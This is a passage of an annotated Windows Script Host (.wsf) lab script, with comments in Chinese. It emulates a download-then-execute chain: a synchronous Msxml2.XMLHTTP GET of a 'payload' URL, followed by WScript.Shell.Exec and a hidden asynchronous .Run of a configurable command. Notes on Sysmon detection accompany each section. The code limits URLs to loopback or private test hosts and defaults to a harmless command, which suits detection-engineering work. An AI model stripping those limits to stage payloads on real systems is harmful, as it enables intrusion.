        if (!keyRes.ok || d.Exists(keyRes.value)) return null; // 拒绝坏键与重复键
        CSKF_SkipJsonWs(st);
        if (st.s.charAt(st.i++) !== ":") return null;
        CSKF_SkipJsonWs(st);
        ch = st.s.charAt(st.i);
        if (ch === "\"") {
            val = CSKF_ReadJsonString(st);
            if (!val.ok) return null;
            d.Add(keyRes.value, val.value);
        } else if (ch === "{" || ch === "[") {
            return null; // 本卡配置不含嵌套结构，避免静默忽略子对象
        } else if (ch === "t" && st.s.substr(st.i, 4) === "true") {
            d.Add(keyRes.value, true); st.i += 4;
        } else if (ch === "f" && st.s.substr(st.i, 5) === "false") {
            d.Add(keyRes.value, false); st.i += 5;
        } else if (ch === "n" && st.s.substr(st.i, 4) === "null") {
            d.Add(keyRes.value, null); st.i += 4;
        } else {
            // 数字：先截取到分隔符，再用 RFC 8259 数字正则严格匹配（排除 NaN/Infinity）。
            start = st.i;
            if (st.s.charAt(st.i) === "-") st.i++;
            while (st.i < st.s.length && /[0-9.eE+-]/.test(st.s.charAt(st.i))) st.i++;
            num = st.s.substring(start, st.i);
            if (!/^-?(0|[1-9][0-9]*)(\.[0-9]+)?([eE][+-]?[0-9]+)?$/.test(num)) return null;
            d.Add(keyRes.value, Number(num));
        }
        CSKF_SkipJsonWs(st);
        ch = st.s.charAt(st.i++);
        if (ch === "}") break;
        if (ch !== ",") return null;
    }
    CSKF_SkipJsonWs(st);
    return (st.i === st.s.length) ? d : null; // 拒绝尾随内容
}
```

条件：见卡头前提；配置文件须为 ASCII 子集 UTF-8 无 BOM、≤1 MiB；本卡所有配置字段为字符串标量，解析器不支持嵌套结构。
检测/噪声：只读配置文件与 `<LOG_FILE>` 写入；解析失败产生 `fatal` 日志，不发起网络、不创建子进程，也不产生 Sysmon 11 业务文件落地。

### 3. WSH 命名参数与四层配置合并

本段读取 WSH 命名参数白名单与 `CSKF_*` 进程环境变量，并按 D02 第 3.2 节顺序合并命令行 > 环境变量 > JSON 字段 > `var` 默认宏。默认配置文件缺失时跳过文件层并记 WARN；显式指定的配置不存在按 `E_ARG`（退出码 1）结束；未知 JSON 字段只记字段名，不打印字段值。

```javascript
// WSF脚本参数与COM.wsf 第 3/12 段：WSH 命名参数与四层配置合并
// 命名参数用 /name:value 或 -name:value；//name 由 WSH 宿主保留，不进入 WScript.Arguments.Named。

// CSKF_GetEnv：读取当前进程环境变量 CSKF_<NAME>，未设置或非 ASCII 时返回空串。
// 输入变量名（不含 CSKF_ 前缀）；输出字符串；环境变量读取失败按未设置处理。
function CSKF_GetEnv(name) {
    try {
        var v = new ActiveXObject("WScript.Shell").Environment("PROCESS")(name);
        return (typeof v === "string") ? v : "";
    } catch (e) { return ""; }
}

// CSKF_ReadNamedArgs：枚举 WScript.Arguments.Named 并做白名单校验，写入全局 g_cli。
// 输入无；输出无；未知选项直接调用 CSKF_FatalAndQuit(1, "E_ARG", ...) 结束进程。
function CSKF_ReadNamedArgs() {
    var allow = { "config": 1, "log-level": 1, "log-file": 1, "payload-url": 1,
                  "command": 1, "mode": 1, "selftest": 1, "help": 1, "timeout-demo": 1 };
    var e = new Enumerator(WScript.Arguments.Named);
    g_cli = {};
    for (; !e.atEnd(); e.moveNext()) {
        var key = LCase(e.item());
        if (!(key in allow)) {
            CSKF_FatalAndQuit(1, "E_ARG", "unknown option /" + key);
        }
        // 布尔开关在 WSH 中值为空串，统一存为 true 以便后续判断。
        g_cli[key] = (key === "selftest" || key === "help" || key === "timeout-demo")
                   ? true : String(WScript.Arguments.Named(e.item()));
    }
}

// CSKF_MergeConfig：四层合并 D02 配置并初始化 g_logLevel/g_logFile。
// 输入无；输出合并后的配置对象 g_cfg；任何失败由 CSKF_FatalAndQuit 写 fatal 并退出 0–4。
function CSKF_MergeConfig() {
    var cfgPath, explicit, rd, d, k, e, jsonLoaded = false;
    CSKF_ReadNamedArgs();
    // 配置入口优先级：/config: > CSKF_CONFIG > CSKF_CONFIG_DEFAULT。
    cfgPath = g_cli["config"] || CSKF_GetEnv("CSKF_CONFIG") || CSKF_CONFIG_DEFAULT;
    explicit = Boolean(g_cli["config"] || CSKF_GetEnv("CSKF_CONFIG"));
    d = new ActiveXObject("Scripting.Dictionary");
    if (explicit || CSKF_FileExists(cfgPath)) {
        rd = CSKF_ReadTextAscii(cfgPath, CSKF_MAX_CFG_BYTES);
        // 显式指定却缺失归 E_ARG(1)；权限问题归 E_PERM(4)；语法/体积问题归 E_JSON/E_FRAME(3)。
        if (!rd.ok) CSKF_FatalAndQuit(rd.code, rd.err, "config read: " + rd.reason);
        d = CSKF_ParseFlatJson(rd.text);
        if (d === null) CSKF_FatalAndQuit(3, "E_JSON", "config JSON invalid or nested");
        jsonLoaded = true;
        // 未知字段只记字段名与 WARN，不输出值，防止误把令牌等敏感字段写入日志。
        e = new Enumerator(d);
        for (; !e.atEnd(); e.moveNext()) {
            k = e.item();
            if (!(k in { "log_level": 1, "log_file": 1, "payload_url": 1, "command": 1 })) {
                CSKF_EmitLog("WARN", "config.unknown_field", 0, "unknown json field: " + k, "", "", -1, -1);
            }
        }
    } else {
        CSKF_EmitLog("WARN", "config.default_missing", 0, "default config not found; using defaults", "", "", -1, -1);
    }
    // 逐字段按 命令行 > 环境变量 > JSON > 默认宏 合并；JSON 字段类型须为字符串。
    var keys = ["log_level", "log_file", "payload_url", "command"];
    var cliNames = { "log_level": "log-level", "log_file": "log-file",
                     "payload_url": "payload-url", "command": "command" };
    var macros = { "log_level": CSKF_LOG_LEVEL_DEFAULT, "log_file": CSKF_LOG_FILE_DEFAULT,
                   "payload_url": CSKF_PAYLOAD_URL_DEFAULT, "command": CSKF_COMMAND_DEFAULT };
    g_cfg = {};
    for (var i = 0; i < keys.length; i++) {
        var name = keys[i];
        var envVal = CSKF_GetEnv("CSKF_" + name.toUpperCase());
        var jsonVal = null;
        if (d.Exists(name)) {
            jsonVal = d.Item(name);
            if (typeof jsonVal !== "string") CSKF_FatalAndQuit(3, "E_VERIFY", "json field must be string: " + name);
        }
        g_cfg[name] = g_cli[cliNames[name]] || envVal || jsonVal || macros[name];
    }
    g_logLevel = CSKF_LEVELS[g_cfg.log_level];
    if (typeof g_logLevel !== "number") CSKF_FatalAndQuit(1, "E_ARG", "log_level not in enum");
    g_logFile = g_cfg.log_file;
    CSKF_EmitLog("INFO", "config.loaded", 0,
        "config loaded: mode=" + (g_cli["mode"] || "chain") + " log_level=" + g_cfg.log_level +
        " json_loaded=" + (jsonLoaded ? "true" : "false"), "", "", -1, -1);
    return g_cfg;
}

// CSKF_FileExists：用 FSO 判断路径是否指向已存在文件，输出布尔值；FSO 不可用时返回 false。
function CSKF_FileExists(path) {
    try { return new ActiveXObject("Scripting.FileSystemObject").FileExists(path); }
    catch (e) { return false; }
}
```

条件：见卡头前提；`CSKF_*` 环境变量仅在当前进程会话生效；配置文件字段类型不符按 `E_VERIFY`（退出码 3）拒绝。
检测/噪声：命名参数出现在 Sysmon 1/4688 的 `cscript.exe` 命令行；`config.default_missing` 与 `config.unknown_field` 为 WARN 级自产日志，不含字段值。

### 4. 配置校验、回环 URL 约束与模式参数

本段在合并后统一校验 `<LOG_FILE>`、`<PAYLOAD_URL>`、`<COMMAND>`、`mode` 与 `/timeout-demo` 出现位置。`CSKF_IsLoopbackOrPrivateUrl` 只放行 `127.0.0.1`、`localhost`、`::1`、私网 IPv4 与 `.test` 测试域名，拒绝 userinfo、查询串、片段与非法端口，避免把靶场脚本误指向真实资产。

```javascript
// WSF脚本参数与COM.wsf 第 4/12 段：配置校验、回环 URL 约束与模式参数
// 所有校验在联网与调用子进程之前完成；失败统一调用 CSKF_FatalAndQuit 退出 1（E_ARG）。

// CSKF_IsLoopbackOrPrivateUrl：判断 url 是否只指向本机回环或隔离靶场地址，输出布尔值。
// 输入绝对 URL 字符串；校验 scheme、主机、端口、路径字符，拒绝 userinfo/?/# 与公网地址。
function CSKF_IsLoopbackOrPrivateUrl(u) {
    var m, host, port, path;
    if (typeof u !== "string" || u.length < 1 || u.length > 512) return false;
    if (u.indexOf("@") >= 0 || u.indexOf("?") >= 0 || u.indexOf("#") >= 0) return false;
    // 拆解 scheme://authority/path；authority 不含 / 与 @。
    m = /^([A-Za-z][A-Za-z0-9+.-]*):\/\/([^/?#]+)(\/[^?#]*)?$/.exec(u);
    if (m === null) return false;
    if (m[1].toLowerCase() !== "http" && m[1].toLowerCase() !== "https") return false;
    path = m[3] || "";
    if (!/^[A-Za-z0-9._~/-]*$/.test(path) || path.indexOf("//") >= 0) return false;
    // 端口部分单独校验 1–65535；缺省端口放行。
    var auth = m[2];
    if (auth.charAt(0) === "[") {
        // IPv6 字面量：本卡仅放行 [::1] 回环。
        if (auth !== "[::1]") return false;
    } else {
        var colon = auth.lastIndexOf(":");
        host = (colon >= 0) ? auth.substring(0, colon) : auth;
        port = (colon >= 0) ? auth.substring(colon + 1) : "";
        if (port !== "" && !/^[0-9]+$/.test(port)) return false;
        if (port !== "" && (Number(port) < 1 || Number(port) > 65535)) return false;
        if (host === "127.0.0.1" || host === "localhost") return true;
        if (/^10\.[0-9]+\.[0-9]+\.[0-9]+$/.test(host)) return true;
        if (/^192\.168\.[0-9]+\.[0-9]+$/.test(host)) return true;
        // 172.16.0.0/12：第二段必须在 16–31 之间。
        var mm = /^172\.([0-9]+)\.[0-9]+\.[0-9]+$/.exec(host);
        if (mm !== null && Number(mm[1]) >= 16 && Number(mm[1]) <= 31) return true;
        // 保留测试域名 .test 仅作本地 DNS/模拟环境使用。
        if (/^[a-z0-9.-]+\.test$/.test(host) && host.indexOf("..") < 0) return true;
        return false;
    }
    return true;
}

// CSKF_ValidateConfig：校验全局 g_cfg 与命令行模式，失败调用 CSKF_FatalAndQuit。
// 输入无；输出无；校验通过才允许进入 HTTP 下载与 WScript.Shell 调用。
function CSKF_ValidateConfig() {
    var mode = g_cli["mode"] || "chain";
    if (mode !== "chain" && mode !== "local") {
        CSKF_FatalAndQuit(1, "E_ARG", "mode must be chain or local");
    }
    if (g_cli["timeout-demo"]) {
        CSKF_FatalAndQuit(1, "E_ARG", "/timeout-demo only valid in timeout job");
    }
    // <LOG_FILE> 长度 ≤260，禁止 .. 路径穿越与驱动器号，避免写到工作目录之外。
    if (g_logFile.length < 1 || g_logFile.length > 260 ||
        g_logFile.indexOf("..") >= 0 || g_logFile.indexOf(":") >= 0) {
        CSKF_FatalAndQuit(1, "E_ARG", "log_file invalid");
    }
    // <PAYLOAD_URL> 仅在 chain 模式下需要；local 模式不发起网络连接。
    if (mode === "chain" && !CSKF_IsLoopbackOrPrivateUrl(g_cfg.payload_url)) {
        CSKF_FatalAndQuit(1, "E_ARG", "payload_url must be loopback/private test URL");
    }
    // <COMMAND> 限单行 1–1024 字符，默认 cmd.exe /c exit /b 0 为无害退出命令。
    if (g_cfg.command.length < 1 || g_cfg.command.length > 1024 ||
        /[\r\n]/.test(g_cfg.command)) {
        CSKF_FatalAndQuit(1, "E_ARG", "command invalid");
    }
    // 位置参数只允许 1 个（<ARG>），长度 ≤256 且不含换行；由 VBScript 桥提供原文。
    if (WScript.Arguments.Count > 1) {
        CSKF_FatalAndQuit(1, "E_ARG", "too many positional arguments");
    }
    var argRaw = CSKF_VbArgRaw();
    if (argRaw.length > 256 || /[\r\n]/.test(argRaw)) {
        CSKF_FatalAndQuit(1, "E_ARG", "ARG invalid");
    }
    return mode;
}
```

条件：见卡头前提；`local` 模式不需要测试服务，但 `<COMMAND>` 与 `<LOG_FILE>` 仍受同样约束。
检测/噪声：本段不改变系统状态；校验失败仅产生 `fatal` 自产日志，无网络出站、无子进程、无业务文件写入。

### 5. Msxml2.XMLHTTP.6.0 同步 GET

本段实现清单行的 `new ActiveXObject("Msxml2.XMLHTTP.6.0")` → `open("GET", "<PAYLOAD_URL>", false)` → `send()` 同步请求，只接受 HTTP 200 且响应体 ≤1 MiB 的回环测试文本。`0x80072EFD` 归 `E_NET`、`0x80072EE2` 归 `E_TIMEOUT`、COM 创建被拒归 `E_PERM`，其余归 `E_NET`（退出码 2）。

```javascript
// WSF脚本参数与COM.wsf 第 5/12 段：Msxml2.XMLHTTP.6.0 同步 GET
// 只读取本机自建服务返回的纯文本，响应体上限 1 MiB，绝不解析或执行响应内容。

// CSKF_ComErrHex：把 COM 异常的 e.number 转成 8 位大写十六进制短码（如 0x80072EFD）。
// 输入异常对象 e；输出 "0xXXXXXXXX" 字符串；无 number 时返回 0x00000000。
function CSKF_ComErrHex(e) {
    var v = (e && typeof e.number === "number") ? (e.number >>> 0) : 0;
    var h = v.toString(16).toUpperCase();
    while (h.length < 8) h = "0" + h;
    return "0x" + h;
}

// CSKF_HttpGetSync：同步 GET url 并返回 {ok, code, err, status, text, remoteAddr, durationMs}。
// 输入已校验的回环/私网 url；失败按 D02 退出码归类，不在函数内直接退出以便记录详细事件。
function CSKF_HttpGetSync(url) {
    var xhr, t0, dt, status, text, hostPort, hex;
    try {
        // ProgID 6.0 对应 MSXML 6；同步标志 false 使 send() 阻塞直到响应或超时。
        xhr = new ActiveXObject("Msxml2.XMLHTTP.6.0");
        t0 = new Date().getTime();
        xhr.open("GET", url, false);
        xhr.send();
        dt = new Date().getTime() - t0;
    } catch (e) {
        // 0x80072EE2 为 WinHTTP 超时，0x80072EFD 为无法连接；0x800A.... 归 COM 权限/禁用。
        hex = CSKF_ComErrHex(e);
        if (hex === "0x800A01AD" || hex === "0x800A0006") {
            return { ok: false, code: 4, err: "E_PERM", reason: "Msxml2.XMLHTTP.6.0 disabled: " + hex };
        }
        if (hex === "0x80072EE2") {
            return { ok: false, code: 2, err: "E_TIMEOUT", reason: "synchronous GET timed out: " + hex };
        }
        return { ok: false, code: 2, err: "E_NET", reason: "synchronous GET failed: " + hex };
    }
    status = xhr.status;
    if (status !== 200) {
        return { ok: false, code: 3, err: "E_VERIFY", reason: "unexpected HTTP status " + status,
                 remoteAddr: CSKF_UrlHostPort(url), durationMs: dt };
    }
    text = xhr.responseText;
    if (typeof text !== "string" || text.length < 1) {
        return { ok: false, code: 3, err: "E_VERIFY", reason: "empty response body",
                 remoteAddr: CSKF_UrlHostPort(url), durationMs: dt };
    }
    if (text.length > CSKF_MAX_BODY_BYTES) {
        return { ok: false, code: 3, err: "E_FRAME", reason: "response body exceeds 1 MiB",
                 remoteAddr: CSKF_UrlHostPort(url), durationMs: dt };
    }
    // 日志只记 IP:端口 与字节数，不打印响应正文，也不保留 xhr 引用到主链之外。
    hostPort = CSKF_UrlHostPort(url);
    xhr = null;
    return { ok: true, code: 0, err: "", status: status, text: text,
             remoteAddr: hostPort, durationMs: dt };
}

// CSKF_UrlHostPort：从已校验 URL 提取 host:port 供 remote_addr 字段使用。
// 输入绝对 URL 字符串；输出 "host:port" 字符串；无显式端口时按 http=80、https=443 补全。
function CSKF_UrlHostPort(url) {
    var m = /^[A-Za-z][A-Za-z0-9+.-]*:\/\/([^/?#]+)/.exec(url);
    if (m === null) return "";
    if (m[1].indexOf(":") >= 0) return m[1];
    return m[1] + (/^https:/i.test(url) ? ":443" : ":80");
}
```

条件：见卡头前提；`<PAYLOAD_URL>` 须已在第 4 段通过回环/私网校验，且本机自建测试服务可返回 HTTP 200 纯文本。
检测/噪声：同步 GET 产生到 `127.0.0.1:<端口>` 的出站 TCP 连接（Sysmon 3，`Initiated:true`；若用 `.test` 域名则另有 Sysmon 22），并伴随 `msxml6.dll` 模块加载（Sysmon 7）；`http.get` 日志只记 `remote_addr`、`bytes` 与 `duration_ms`。

### 6. WScript.Shell.Exec / .Run 与 COM 错误分类

本段实现清单行的 `new ActiveXObject("WScript.Shell").Exec("<COMMAND>")` 与 `.Run`，并给出 `CSKF_FatalAndQuit`。`Exec` 读取 `StdOut`/`StdErr` 长度并记录 `ExitCode`（仅作返回信息，不把输出正文写入日志）；`Run` 使用窗口样式 `0` 与异步 `false`，返回 `0` 仅代表提交成功。

```javascript
// WSF脚本参数与COM.wsf 第 6/12 段：WScript.Shell.Exec / .Run 与退出处理
// 仅执行默认无害命令 cmd.exe /c exit /b 0 或读者在隔离靶场自填的等价短命令。

// CSKF_ShellExec：用 WScript.Shell.Exec 同步启动命令并读取输出流长度。
// 输入单行命令 cmd；输出 {ok, code, err, stdoutLen, stderrLen, exitCode}；
// ReadAll 会阻塞至子进程关闭管道，故调用方须保证命令输出有界、快速结束。
function CSKF_ShellExec(cmd) {
    var sh, ex, out, errOut, exitCode;
    try {
        sh = new ActiveXObject("WScript.Shell");
        ex = sh.Exec(cmd); // 返回 WshScriptExec；Status=0 运行中，1 已结束
        out = ex.StdOut.ReadAll();
        errOut = ex.StdErr.ReadAll();
        // 流关闭后读取 ExitCode；某些宿主版本下该属性在极快退出时可能仍不可用。
        exitCode = (ex.Status === 1) ? ex.ExitCode : -1;
    } catch (e) {
        var hex = CSKF_ComErrHex(e);
        if (hex === "0x800A01AD" || hex === "0x800A0006") {
            return { ok: false, code: 4, err: "E_PERM", reason: "WScript.Shell disabled: " + hex };
        }
        return { ok: false, code: 2, err: "E_INTERNAL", reason: "Exec failed: " + hex };
    }
    sh = null;
    ex = null;
    // 只回传长度与退出码，输出正文不进入日志，防止误记录凭据或测试数据。
    return { ok: true, code: 0, err: "", stdoutLen: out.length,
             stderrLen: errOut.length, exitCode: exitCode };
}

// CSKF_ShellRun：用 WScript.Shell.Run 以隐藏窗口、异步方式提交命令。
// 输入单行命令 cmd；输出 {ok, code, err, submitted}；rv=0 仅表示提交，不是子进程退出码。
function CSKF_ShellRun(cmd) {
    var sh, rv;
    try {
        sh = new ActiveXObject("WScript.Shell");
        rv = sh.Run(cmd, 0, false); // 0=隐藏窗口；false=不等待返回
    } catch (e) {
        var hex = CSKF_ComErrHex(e);
        if (hex === "0x800A01AD" || hex === "0x800A0006") {
            return { ok: false, code: 4, err: "E_PERM", reason: "WScript.Shell disabled: " + hex };
        }
        return { ok: false, code: 2, err: "E_INTERNAL", reason: "Run failed: " + hex };
    }
    sh = null;
    return { ok: true, code: 0, err: "", submitted: (rv === 0) };
}

// CSKF_FatalAndQuit：按 D02 第 4/5 节写一条 fatal JSONL 并以 code(0–4) 退出进程。
// 输入退出码 code、错误短码 shortCode 与单行原因 detail；无返回值，调用 WScript.Quit 终止。
function CSKF_FatalAndQuit(code, shortCode, detail) {
    CSKF_EmitLog("ERROR", "fatal", code, "aborted", shortCode + ": " + detail, "", -1, -1);
    WScript.Quit(code);
}
```

条件：见卡头前提；`<COMMAND>` 已在第 4 段校验为单行且 ≤1024 字符；`Exec` 的子进程输出须有界，避免管道阻塞。
检测/噪声：`Exec` 与 `Run` 产生的子进程以 `cscript.exe`/`wscript.exe` 为 `ParentImage`（Sysmon 1 / 4688），窗口样式 `0` 不隐藏进程创建记录；`shell.exec`/`shell.run` 日志不含命令全文与输出正文。

### 7. 只读自检与跨引擎桥调用

本段实现 `CSKF_RunSelftest`：核对宿主为 `cscript.exe`/`wscript.exe` 且 `WScript.Version` ≥ 5.8，调用第 9 段的 VBScript 桥函数确认跨引擎标量传递，仅实例化 `WScript.Shell` 与 `Msxml2.XMLHTTP.6.0` 两个 COM 对象做可用性探测。自检不调用 `open`/`send`/`Exec`/`Run`，不写业务文件，不启动子进程，只追加 `<LOG_FILE>` 自身日志。

```javascript
// WSF脚本参数与COM.wsf 第 7/12 段：只读自检与跨引擎桥调用
// 探测 COM 可用性但不触发任何网络、命令执行或业务写盘；供校验命令使用。

// CSKF_HostBasename：取 WScript.FullName 的文件名部分，返回小写宿主名。
// 输入完整路径；输出 cscript.exe/wscript.exe 等；无路径分隔符时原样小写返回。
function CSKF_HostBasename(full) {
    var p = String(full).replace(/\//g, "\\");
    var i = p.lastIndexOf("\\");
    return LCase((i >= 0) ? p.substr(i + 1) : p);
}

// CSKF_RunSelftest：只读核对宿主版本、跨引擎桥与 COM 可用性，返回摘要字符串。
// 输入无；输出单行摘要；不满足前提时调用 CSKF_FatalAndQuit(3 或 4, ...) 退出。
function CSKF_RunSelftest() {
    var host = CSKF_HostBasename(WScript.FullName);
    var parts = String(WScript.Version).split(".");
    var major = Number(parts[0]) || 0, minor = Number(parts[1]) || 0;
    var argInfo, pathInfo, vbInfo, sh, xhr;
    // 宿主与 WSH 版本校验：Windows 10/11 自带 WSH 5.8。
    if (host !== "cscript.exe" && host !== "wscript.exe") {
        CSKF_FatalAndQuit(3, "E_VERIFY", "unexpected WSH host");
    }
    if (major < 5 || (major === 5 && minor < 8)) {
        CSKF_FatalAndQuit(3, "E_VERIFY", "WSH 5.8 required");
    }
    CSKF_EmitLog("DEBUG", "host.info", 0, "host=" + host + " wsh=" + WScript.Version, "", "", -1, -1);
    // 跨引擎标量调用：JScript -> VBScript -> JScript，验证混编作业的函数可见性。
    vbInfo = CSKF_VbHostInfo();
    argInfo = CSKF_VbArgInfo();
    pathInfo = CSKF_VbPathInfo();
    CSKF_EmitLog("INFO", "cross.engine", 0, "VBScript bridge ok: " + vbInfo, "", "", -1, -1);
    // 只读实例化两个 COM 对象；不调用 open/send/Exec/Run，不产生网络与子进程。
    try {
        sh = new ActiveXObject("WScript.Shell");
        xhr = new ActiveXObject("Msxml2.XMLHTTP.6.0");
        CSKF_EmitLog("DEBUG", "com.probe", 0, "WScript.Shell and Msxml2.XMLHTTP.6.0 available", "", "", -1, -1);
        sh = null; xhr = null;
    } catch (e) {
        CSKF_FatalAndQuit(4, "E_PERM", "COM probe failed: " + CSKF_ComErrHex(e));
    }
    CSKF_EmitLog("INFO", "selftest.ok", 0,
        "offline WSF self-check passed (no http, no exec, no run)", "", "", -1, -1);
    return "selftest ok: host=" + host + " wsh=" + WScript.Version +
           " " + argInfo + " " + pathInfo + " no_http=1 no_exec=1 no_run=1";
}
```

条件：见卡头前提；WSH 版本低于 5.8 或宿主非 `cscript.exe`/`wscript.exe` 按 `E_VERIFY`（退出码 3）结束；COM 被禁用按 `E_PERM`（退出码 4）结束。
检测/噪声：自检进程可见 Sysmon 1 中带 `//Job:` 与 `/selftest` 的命令行；无 Sysmon 3 出站、无子进程、无业务文件落地，可作为对照组。

### 8. JScript 主链与 fatal 退出

本段实现 `CSKF_RunChain`：先记录宿主、`<ARG>` 与 `WScript.ScriptFullName` 信息，再按 `mode` 走 `Msxml2.XMLHTTP.6.0` 同步 GET 或本地确定性测试文本，随后依次调用 `WScript.Shell.Exec` 与 `.Run`，输出 `chain.ok`。任一失败通过 `CSKF_FatalAndQuit` 记 `fatal` 并退出；本段末尾闭合 JScript 的 `<![CDATA[` 与 `</script>`，交棒给第 9 段的 VBScript 块。

```javascript
// WSF脚本参数与COM.wsf 第 8/12 段：JScript 主链与 fatal 退出
// 主链只处理回环测试文本与无害本地命令；不解析、不执行下载内容，不写业务产物。

// CSKF_RunChain：执行「参数/路径采集 -> 同步 GET 或本地字节 -> Exec -> Run」主链。
// 输入无（读取全局 g_cfg/g_cli 与 VBScript 桥）；输出退出码 0，失败由 CSKF_FatalAndQuit 退出。
function CSKF_RunChain() {
    var mode = g_cli["mode"] || "chain";
    var argRaw = CSKF_VbArgRaw();
    var pathInfo = CSKF_VbPathInfo();
    var http, text, execRes, runRes, t0, dt;
    // 记录宿主与路径/参数长度，不打印 <ARG> 与 <WSF_FILE> 原文。
    CSKF_EmitLog("INFO", "host.info", 0,
        "host=" + CSKF_HostBasename(WScript.FullName) + " wsh=" + WScript.Version, "", "", -1, -1);
    CSKF_EmitLog("INFO", "arg.read", 0,
        "WScript.Arguments.Item(0) read: count=" + WScript.Arguments.Count + " len=" + argRaw.length,
        "", "", -1, -1);
    CSKF_EmitLog("DEBUG", "cross.engine", 0, "VBScript path info: " + pathInfo, "", "", -1, -1);
    if (mode === "local") {
        // local 模式用确定性 ASCII 文本替代 HTTP，便于无测试服务时核对后续 COM 链。
        text = "CSKF-LAB-WSF-TEST-PAYLOAD-0123456789";
        CSKF_EmitLog("INFO", "local.bytes", 0, "deterministic local test text prepared",
                     "", "", text.length, -1);
    } else {
        // chain 模式同步 GET <PAYLOAD_URL>；失败按 E_NET/E_TIMEOUT/E_VERIFY/E_FRAME/E_PERM 退出。
        http = CSKF_HttpGetSync(g_cfg.payload_url);
        if (!http.ok) {
            CSKF_FatalAndQuit(http.code, http.err, http.reason);
        }
        text = http.text;
        CSKF_EmitLog("INFO", "http.get", 0, "Msxml2.XMLHTTP.6.0 synchronous GET ok: status=200",
                     "", http.remoteAddr, text.length, http.durationMs);
    }
    // Exec 同步等待子进程关闭输出管道；只记长度与退出码，不记录输出正文。
    t0 = new Date().getTime();
    execRes = CSKF_ShellExec(g_cfg.command);
    dt = new Date().getTime() - t0;
    if (!execRes.ok) CSKF_FatalAndQuit(execRes.code, execRes.err, execRes.reason);
    CSKF_EmitLog("INFO", "shell.exec", 0,
        "WScript.Shell.Exec finished: stdout_len=" + execRes.stdoutLen +
        " stderr_len=" + execRes.stderrLen + " exit_code=" + execRes.exitCode,
        "", "", -1, dt);
    // Run 异步隐藏提交，rv=0 仅表示提交；真正子进程结果须在 Sysmon 1 / 4688 关联。
    runRes = CSKF_ShellRun(g_cfg.command);
    if (!runRes.ok) CSKF_FatalAndQuit(runRes.code, runRes.err, runRes.reason);
    CSKF_EmitLog("INFO", "shell.run", 0,
        "WScript.Shell.Run submitted (hidden, async); rc is not child exit code", "", "", -1, -1);
    CSKF_EmitLog("INFO", "chain.ok", 0, "lab chain finished", "", "", -1, -1);
    return 0;
}
    ]]></script>
```

条件：见卡头前提；`chain` 模式需要自建测试服务返回 HTTP 200 纯文本，`local` 模式无需网络服务；`<COMMAND>` 须输出有界且快速结束。
检测/噪声：本段触发 Sysmon 1（宿主与子进程）、3/22（仅 `chain` 模式的出站与可能的 DNS 查询）、7（`jscript.dll`/`msxml6.dll` 加载）与 AMSI WSH 扫描；`/selftest` 不进入本段。

### 9. VBScript 参数与 WScript.ScriptFullName 采集

本段开始同一 `<job>` 的 VBScript `<script>` 块，实现清单行要求的 `WScript.Arguments.Item(0)` 与 `WScript.ScriptFullName` 读取，并以标量字符串暴露给 JScript 主链。`CSKF_VbArgRaw` 返回 `<ARG>` 原文供长度校验，`CSKF_VbArgInfo` 只返回计数与长度以免把参数内容写入日志，`CSKF_VbScriptDir` 由 `WScript.ScriptFullName` 推导 `.wsf` 所在目录用于外链脚本路径定位。

```vb
    <script language="VBScript"><![CDATA[
' WSF脚本参数与COM.wsf 第 9/12 段：VBScript 参数与 WScript.ScriptFullName 采集
' 本块与第 1–8 段的 JScript 块同属作业 CSKF-R-C2X-176，共享全局函数作用域。
' 跨引擎只传标量（字符串/数字），不传递 COM 对象或字节数组。

' CSKF_VbArgRaw：返回第一个位置参数 <ARG> 原文，没有位置参数时返回空串。
' 输入无；输出字符串。WScript.Arguments 默认集合即 Unnamed，故 .Item(0) 是 <ARG>。
Function CSKF_VbArgRaw()
    Dim args
    Set args = WScript.Arguments
    CSKF_VbArgRaw = ""
    If args.Count > 0 Then CSKF_VbArgRaw = CStr(args.Item(0))
End Function

' CSKF_VbArgInfo：返回位置参数计数与长度的标量摘要，不含 <ARG> 内容。
' 输入无；输出 "arg_count=N;arg_len=M" 字符串；用于 JScript 日志避免泄漏参数原文。
Function CSKF_VbArgInfo()
    Dim args
    Set args = WScript.Arguments
    CSKF_VbArgInfo = "arg_count=" & CStr(args.Count) & ";arg_len=" & CStr(Len(CSKF_VbArgRaw()))
End Function

' CSKF_VbHostInfo：返回 VBScript 侧看到的宿主名与 WSH 版本标量摘要。
' 输入无；输出 "host_vb=...;wsh=..." 字符串；供跨引擎桥与自检核对。
Function CSKF_VbHostInfo()
    Dim full, p, nm
    full = LCase(WScript.FullName)
    p = InStrRev(full, "\")
    nm = full
    If p > 0 Then nm = Mid(full, p + 1)
    CSKF_VbHostInfo = "host_vb=" & nm & ";wsh=" & CStr(WScript.Version)
End Function

' CSKF_VbScriptDir：从 WScript.ScriptFullName 取 .wsf 所在目录（含末尾反斜杠）。
' 输入无；输出目录字符串；用于按 .wsf 所在位置解释 <JS_SRC> 相对路径。
Function CSKF_VbScriptDir()
    Dim full, p
    full = WScript.ScriptFullName
    p = InStrRev(full, "\")
    If p > 0 Then
        CSKF_VbScriptDir = Left(full, p)
    Else
        CSKF_VbScriptDir = ""
    End If
End Function

' CSKF_VbPathInfo：返回 .wsf 文件名、目录存在标志与完整路径长度的标量摘要。
' 输入无；输出 "script=...;has_dir=...;full_len=..."；不把完整路径写入日志。
Function CSKF_VbPathInfo()
    Dim dir
    dir = CSKF_VbScriptDir()
    CSKF_VbPathInfo = "script=" & WScript.ScriptName & _
                      ";has_dir=" & CStr(Abs(Len(dir) > 0)) & _
                      ";full_len=" & CStr(Len(WScript.ScriptFullName))
End Function
```

条件：见卡头前提；`<ARG>` 须为 `<WSF_FILE>` 后的第一个位置参数，命名参数不会进入 `WScript.Arguments` 默认集合。
检测/噪声：`WScript.Arguments.Item(0)` 与 `WScript.ScriptFullName` 是进程内属性读取，不产生独立系统事件；`arg.read`/`cross.engine` 日志由第 8 段触发。

### 10. VBScript 入口 Main 与作业闭合

本段实现 `CSKF_VbMain` 与 `Main`，按 `/help`、`/selftest`、正常主链分派到 JScript 函数，并用 `On Error Resume Next` 兜底捕获 VBScript 侧未预期宿主异常（按 `E_INTERNAL`，退出码 2）。末尾闭合本作业的 `]]></script>` 与 `</job>`；因它是主作业中的最后一段，其 `Main` 调用即整卡入口。

```vb
' WSF脚本参数与COM.wsf 第 10/12 段：VBScript 入口 Main 与作业闭合
' 分派顺序：/help -> /selftest -> 正常主链；JScript 内部失败已自行记 fatal 并 Quit。

' CSKF_VbMain：参数分派、四层配置合并、校验与执行，返回前以 WScript.Quit 结束进程。
' 输入无；输出无；未知/非法参数退出 1，JSON/版本错误退出 3，COM 被拒退出 4，
